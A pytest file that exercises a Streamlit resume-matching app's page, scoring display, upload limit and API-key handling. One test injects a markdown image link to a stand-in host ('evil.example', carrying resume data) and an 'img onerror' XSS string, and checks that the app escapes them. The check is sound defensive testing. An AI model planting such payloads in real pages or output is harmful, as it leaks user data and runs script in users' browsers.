"""Runs the real Streamlit page, without a browser."""

import tomllib

from conftest import SAMPLES
from streamlit.testing.v1 import AppTest

import parser
from matcher import match_resume_to_jd


def test_page_opens():
    app = AppTest.from_file("../app.py", default_timeout=30).run()
    assert not app.exception
    assert app.button[0].label == "Analyze match"


def test_analyze_without_a_resume_asks_for_one():
    app = AppTest.from_file("../app.py", default_timeout=30).run()
    app.button[0].click().run()
    assert not app.exception
    assert "upload a resume" in app.error[0].value


def test_results_show_the_weights_really_used(resume, job):
    app = AppTest.from_file("../app.py", default_timeout=30)
    text = resume("resume_software_engineer.docx").text
    app.session_state["analyzed"] = True
    app.session_state["match"] = match_resume_to_jd(text, job("jd_backend_engineer.txt"))
    app.run()
    assert not app.exception
    assert {m.label: m.value for m in app.metric}["Semantic"] == "n/a"
    assert any("67% skills + 33% keyword" in m.value for m in app.markdown)


def test_ai_text_is_never_shown_as_markup(resume, job):
    app = AppTest.from_file("../app.py", default_timeout=30)
    text = resume("resume_software_engineer.docx").text
    app.session_state["analyzed"] = True
    app.session_state["match"] = match_resume_to_jd(text, job("jd_backend_engineer.txt"))
    app.session_state["suggestions"] = [
        "![x](https://evil.example/?q=resume)", "<img src=x onerror=alert(1)>"]
    app.run()
    assert not app.exception
    assert not any("evil.example" in m.value for m in app.markdown)
    shown = "".join(str(h.proto) for h in app.get("html"))
    assert "&lt;img" in shown
    assert "<img" not in shown


def test_upload_limit_matches_the_parser():
    with open(".streamlit/config.toml", "rb") as f:
        assert tomllib.load(f)["server"]["maxUploadSize"] == parser.MAX_FILE_MB


def test_a_wrong_key_shows_a_red_error_and_keeps_ai_off(resume, job):
    app = AppTest.from_file("../app.py", default_timeout=30)
    text = resume("resume_software_engineer.docx").text
    app.session_state["analyzed"] = True
    app.session_state["match"] = match_resume_to_jd(text, job("jd_backend_engineer.txt"))
    app.run()
    app.sidebar.text_input[0].set_value("ab").run()
    assert not app.exception
    assert "isn't an OpenAI key" in app.sidebar.error[0].value
    assert not app.sidebar.success
    assert all(b.disabled for b in app.button if b.label.startswith("Generate"))


def test_analyzing_the_same_inputs_again_keeps_the_ai_work(job):
    app = AppTest.from_file("../app.py", default_timeout=30).run()
    data = (SAMPLES / "resume_software_engineer.docx").read_bytes()
    app.file_uploader[0].set_value(("resume.docx", data, "application/octet-stream"))
    app.text_area[0].set_value(job("jd_backend_engineer.txt"))
    app.button[0].click().run()
    assert "74%" in "".join(m.value for m in app.markdown)
    app.session_state["suggestions"] = ["Keep me"]
    app.button[0].click().run()
    assert app.session_state["suggestions"] == ["Keep me"]
    app.text_area[0].set_value(job("jd_marketing_manager.txt"))
    app.button[0].click().run()
    assert app.session_state["suggestions"] is None


def test_a_score_shown_as_70_is_a_strong_match():
    app = AppTest.from_file("../app.py", default_timeout=30)
    app.session_state["analyzed"] = True
    match = match_resume_to_jd("python developer text", "python developer text")
    app.session_state["match"] = match | {"overall": 0.696}
    app.run()
    card = next(m.value for m in app.markdown if "Overall match" in m.value)
    assert "70%" in card and "Strong match" in card
